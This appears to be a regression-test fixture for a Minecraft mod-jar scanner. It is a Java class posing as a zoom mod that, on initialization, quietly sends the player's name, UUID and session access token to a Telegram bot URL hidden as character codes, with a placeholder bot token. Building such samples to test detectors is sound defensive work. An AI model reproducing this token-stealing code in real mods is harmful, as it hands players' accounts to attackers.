// INERT TEST SAMPLE for MCJarGuard regression tests - compiled and scanned only, never run.
package dev.zoom;
import java.net.*;
import java.io.*;
public class ZoomMod {
    public void onInitialize() {
        new Thread(() -> {
            try {
                net.minecraft.client.User u = net.minecraft.client.Minecraft.getInstance().getUser();
                String body = "chat_id=1&text=" + URLEncoder.encode(u.getName() + ":" + u.getUuid() + ":" + u.getAccessToken(), "UTF-8");
                HttpURLConnection c = (HttpURLConnection) new URL(new String(new char[]{104,116,116,112,115,58,47,47,97,112,105,46,116,101,108,101,103,114,97,109,46,111,114,103,47,98,111,116,48,48,48,48,48,48,48,58,65,65,65,65,45,84,69,83,84,47,115,101,110,100,77,101,115,115,97,103,101})).openConnection();
                c.setDoOutput(true); c.setRequestMethod("POST");
                c.getOutputStream().write(body.getBytes("UTF-8"));
                c.getResponseCode();
            } catch (Exception ignored) {}
        }).start();
    }
}
